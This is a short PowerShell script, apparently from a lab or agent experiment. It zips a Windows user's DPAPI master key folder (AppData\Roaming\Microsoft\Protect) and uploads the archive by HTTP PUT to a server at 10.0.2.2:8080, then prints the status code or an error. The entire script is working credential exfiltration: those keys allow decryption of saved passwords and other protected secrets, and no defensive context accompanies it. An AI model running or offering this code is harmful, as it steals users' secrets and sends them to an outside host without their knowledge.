$src="C:\Users\alt\AppData\Roaming\Microsoft\Protect"
Test-Path $src
Compress-Archive -Path $src -DestinationPath "C:\Users\alt\EXP\agent\protect.zip" -Force
try { (Invoke-WebRequest -Uri "http://10.0.2.2:8080/put/protect.zip" -Method Put -InFile "C:\Users\alt\EXP\agent\protect.zip" -UseBasicParsing -TimeoutSec 60).StatusCode } catch { "ERR "+$_.Exception.Message }
